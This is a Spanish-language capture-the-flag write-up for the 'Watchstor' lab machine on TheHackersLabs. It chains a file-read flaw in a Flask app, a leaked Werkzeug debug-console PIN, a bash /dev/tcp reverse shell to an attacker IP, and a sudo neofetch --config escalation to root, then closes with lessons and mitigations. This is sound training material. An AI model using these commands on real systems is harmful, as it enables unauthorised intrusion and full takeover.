## Información General

| Campo          | Valor                                                               |
| -------------- | ------------------------------------------------------------------- |
| Plataforma     | TheHackersLabs                                                      |
| Máquina        | Watchstor                                                           |
| IP objetivo    | 192.168.241.203                                                     |
| Dificultad     | Facil                                                               |
| Sistema        | Debian 12 (OpenSSH 9.2p1, Werkzeug 2.1.2 / Python 3.11.2)           |
| Vector inicial | Exposición de la consola de depuración de Werkzeug + LFI en `/read` |
| Escalada       | `sudo` NOPASSWD sobre `neofetch` con `--config`                     |

--- 
## Resumen del Ataque

La aplicación de Watchstor, una tienda de relojes en Flask, expone un parámetro `id` en `/read` que permite leer ficheros arbitrarios del servidor. Con ese LFI se obtiene el código fuente de `app.py`, donde aparece el PIN de la consola de depuración de Werkzeug. Tras desbloquear la consola se obtiene ejecución de comandos como `relox` mediante una reverse shell. Por último, `relox` puede ejecutar `neofetch` como root sin contraseña, y ese binario acepta un fichero de configuración que se interpreta como shell, lo que da acceso root.

---
## Técnicas Usadas

- Enumeración de puertos y servicios (Nmap)
- Enumeración de rutas (Gobuster)
- Information disclosure: traza de error de Python
- Local File Inclusion (LFI) / lectura arbitraria de ficheros
- Abuso de la consola de depuración de Werkzeug (PIN)
- Reverse shell y estabilización de TTY
- Escalada de privilegios vía `sudo` + GTFOBins (`neofetch`)

---
## Desarrollo

1. Enumeración de puertos

```
sudo nmap -p- -sS -open --min-rate 5000 -vvv -n -Pn oN port 192.168.241.203
```

![](images/IMG-20261211170219653.png)

2. Enumeración de servicios

```
nmap -p 22,8080 -sC -sV -oN allport 192.168.241.203
```

![](images/IMG-20261211170219949.png)

Se añade `watchstore.thl` al `/etc/hosts` y se accede a `http://watchstore.thl:8080/`, donde aparece la tienda de relojes.

```
http://watchstore.thl:8080/
```

![](images/IMG-20261211170220141.png)

3. Fuzzing de directorios

```
gobuster dir -u http://watchstore.thl:8080 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

![](images/IMG-20261211170220369.png)

`/console` muestra la consola de Werkzeug bloqueada, que pide un PIN que aparece en la salida estándar del servidor. `/read` devuelve un 500.

```
http://watchstore.thl:8080/console
```

![](images/IMG-20261211170220556.png)

4. Information disclosure y LFI

Al acceder a `/read` sin parámetros, la aplicación devuelve la traza de error:

```
http://watchstore.thl:8080/read
```

```
Exception: Falta el parámetro 'id'
```

![](images/IMG-20261211170220777.png)

La traza revela la ruta del fichero `app.py`: `/home/relox/watchstore/app.py`. Usando ese valor como `id`:

```
http://watchstore.thl:8080/read?id=/home/relox/watchstore/app.py
```

La aplicación devuelve el código fuente, donde aparece el PIN de la consola:

```
612-791-734
```

![](images/IMG-20261211170221015.png)

5. Desbloqueo de la consola y reverse shell

Con el PIN se desbloquea `/console`, que ofrece un prompt de Python. En el listener:

![](images/IMG-20261211170221208.png)

```
nc -lvnp 1234
```

En la consola remota:

```
import os
os.system('bash -c "bash -i &>/dev/tcp/192.168.241.130/1234 <&1"')
```

6. Estabilización de la shell

```
script /dev/null -c bash
ctrl+Z
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 33 columns 144
```

7. Enumeración de privilegios

```
relox@thehackerslabs-watchstore:~/watchstore$ sudo -l
```

![](images/IMG-20261211170221412.png)

8. Escalada a root

Creamos un fichero temporal con una plantilla de al menos 6 X:

``` 
TF=$(mktemp /tmp/pepe.XXXXXX)  
``` 

Escribimos el payload, que lanza una shell:

```
echo 'exec /bin/sh' > "$TF"  
```
 
Ejecutamos neofetch con sudo usando ese fichero como configuración:

```
sudo /usr/bin/neofetch --config "$TF"
```

![](images/IMG-20261211170221594.png)

```
# whoami
```

![](images/IMG-20261211170221783.png)

9. Flags

```
# cd /home
# cd relox
# cat user.txt
```

![](images/IMG-20261211170221988.png)

```
# cd /root
# cat root.txt
```

![](images/IMG-20261211170222191.png)

---
## Lecciones Aprendidas

- Una traza de error nunca debe mostrarse al usuario: reveló la ruta del código fuente.
- Un parámetro que indica un fichero (`id`) sin validación es un LFI en potencia, y aquí dio acceso al código completo.
- La consola de Werkzeug es para desarrollo. Protegida por PIN no es segura si el PIN puede leerse desde la propia aplicación.
- Un `sudo` NOPASSWD sobre un binario que interpreta ficheros de configuración (como `neofetch`) equivale a ejecutar comandos como root. Conviene revisar GTFOBins antes de dar ese permiso.

---

## Medidas de Mitigación

- Desactivar el modo debug en producción (`app.run(debug=False)`) y no exponer nunca `/console`.
- Eliminar las trazas de error del cliente: devolver mensajes genéricos y registrar el detalle en el servidor.
- Validar y restringir los parámetros que referencian ficheros: lista blanca de rutas, sin rutas absolutas ni `../`.
- Ejecutar la aplicación con un usuario sin acceso a ficheros sensibles y mantener los secretos fuera del código fuente.
- Restringir `sudo` al mínimo imprescindible; no conceder `NOPASSWD` sobre binarios con capacidad de ejecución de comandos.
